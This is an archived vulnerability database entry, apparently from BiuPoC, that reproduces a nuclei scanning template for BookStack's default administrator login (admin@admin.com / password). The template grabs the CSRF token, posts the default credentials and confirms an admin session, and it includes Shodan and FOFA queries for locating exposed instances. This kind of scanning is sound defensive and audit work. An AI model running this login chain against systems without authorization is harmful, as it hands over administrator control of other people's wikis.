---
title: 'bookstack-default-login: BookStack - Default Login'
cve: ''
severity: 高危
type: ''
vendor: bookstackapp
product: bookstack
published: '2026-12-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/bookstack/bookstack-default-login.yaml
biupoc_url: https://poc.biu.life/ti/DfUomytXG04XI6Hz-pZf63hyEjtCODc_InnQ4uD1zmQP3nJDhDv4YieUJv2N4GN4VjxZhRBiKrIAS8O93bHqOQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/bookstack/bookstack-default-login.yaml
---

# bookstack-default-login: BookStack - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DfUomytXG04XI6Hz-pZf63hyEjtCODc_InnQ4uD1zmQP3nJDhDv4YieUJv2N4GN4VjxZhRBiKrIAS8O93bHqOQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：bookstack
- **收录日期**：2026-12-08
- **PoC 状态**：Public

## 描述

BookStack contains a default login caused by the install migration creating the administrator account admin@admin.com with the password password and only recommending a change after the first login, letting remote attackers sign in as administrator and control all books, pages, users and settings.

## PoC

```yaml
id: bookstack-default-login

info:
  name: BookStack - Default Login
  author: s4e-io
  severity: high
  description: |
    BookStack contains a default login caused by the install migration creating the administrator account admin@admin.com with the password password and only recommending a change after the first login, letting remote attackers sign in as administrator and control all books, pages, users and settings.
  reference:
    - https://www.bookstackapp.com/docs/admin/installation/
    - https://github.com/BookStackApp/BookStack
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
    cpe: cpe:2.3:a:bookstackapp:bookstack:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    vendor: bookstackapp
    product: bookstack
    shodan-query: http.html:"BookStack"
    fofa-query: body="BookStack" || title="bookstack"
  tags: bookstack,default-login

variables:
  username: "admin@admin.com"
  password: "password"

flow: http(1) && http(2) && http(3)

http:
  - raw:
      - |
        GET /login HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        internal: true
        dsl:
          - 'contains_all(body, "name=\"_token\"", "name=\"email\"", "name=\"password\"")'
          - 'contains(header, "bookstack_session")'
          - 'status_code == 200'
        condition: and

    extractors:
      - type: regex
        name: csrf
        part: body
        group: 1
        regex:
          - 'name="_token"\s+value="([^"]+)"'
        internal: true

  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        _token={{csrf}}&email={{url_encode(username)}}&password={{url_encode(password)}}

    matchers:
      - type: dsl
        internal: true
        dsl:
          - '!contains(location, "/login")'
          - 'status_code == 302'
        condition: and

  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "class=\"user-name", "/logout\"")'
          - 'contains(content_type, "text/html")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a0047304502210095f4ff9e3ef63e579bbcd0463dabeacae9dc9c3709f41e1300d22f013352e7900220072d63d0f9d38b419e145ba2c822664f9d8e6534f4e42068763257af3751fc56:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_bookstack-default-login-bookstack-default-login.yaml`](../../pocs/2026/2026_bookstack-default-login-bookstack-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/bookstack/bookstack-default-login.yaml
